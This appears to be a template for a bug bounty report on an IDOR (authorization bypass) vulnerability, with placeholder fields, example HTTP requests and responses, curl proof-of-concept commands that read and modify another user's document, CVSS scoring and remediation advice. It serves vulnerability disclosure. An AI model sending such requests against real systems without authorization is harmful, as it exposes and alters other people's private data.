# IDOR Report Template

## Title
`IDOR in [endpoint] allows [read/modify/delete] of [resource] via [parameter]`

---

## Summary
An Insecure Direct Object Reference vulnerability in [endpoint] allows an authenticated user to [access/modify/delete] [resources] belonging to other users by manipulating the [parameter] value.

## Vulnerability Details
- **Type**: CWE-639: Authorization Bypass Through User-Controlled Key
- **URL/Asset**: [exact URL]
- **Parameter**: [parameter name, e.g., user_id, document_id]
- **Severity**: [Medium/High] (CVSS: X.X)

## Steps to Reproduce
1. Create two test accounts:
   - **Account A** (attacker): user_a@test.com (ID: 101)
   - **Account B** (victim): user_b@test.com (ID: 102)
2. Log in as Account B and create a [resource] (note the resource ID)
3. Log in as Account A
4. Send the following request, replacing the ID with Account B's resource ID:
   ```
   GET /api/v2/users/102/documents/456
   Authorization: Bearer [Account_A_Token]
   ```
5. Observe: Account A receives Account B's [resource] data

## HTTP Request (as Account A accessing Account B's data)
```
GET /api/v2/users/102/documents/456 HTTP/1.1
Host: target.com
Authorization: Bearer eyJ...[ACCOUNT_A_TOKEN]
Content-Type: application/json
```

## HTTP Response
```
HTTP/1.1 200 OK
Content-Type: application/json

{
  "id": 456,
  "user_id": 102,
  "title": "Account B's private document",
  "content": "This should only be visible to Account B"
}
```

## Proof of Concept
```bash
# As Account A, access Account B's resource
curl -X GET https://target.com/api/v2/users/102/documents/456 \
  -H "Authorization: Bearer ACCOUNT_A_TOKEN"

# Response contains Account B's data (200 OK)

# For write IDOR:
curl -X PUT https://target.com/api/v2/users/102/documents/456 \
  -H "Authorization: Bearer ACCOUNT_A_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"title": "Modified by attacker"}'
```

## Impact
An attacker can [access/modify/delete] any user's [resources] by iterating through predictable IDs. This affects:
- **Data confidentiality**: Access to [number] users' private [resource type]
- **Data integrity**: Ability to modify other users' [resources] (if write IDOR)
- **Scope**: All authenticated users are potentially affected

## CVSS Guidance
- Read-only IDOR: AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N = **6.5**
- Read + Write IDOR: AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N = **8.1**
- Delete IDOR: AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H = **8.1**

## Suggested Remediation
- Implement server-side authorization checks verifying the requesting user owns the referenced resource
- Use indirect references or non-predictable UUIDs instead of sequential integer IDs
- Apply consistent access control across all HTTP methods (GET, POST, PUT, DELETE, PATCH)
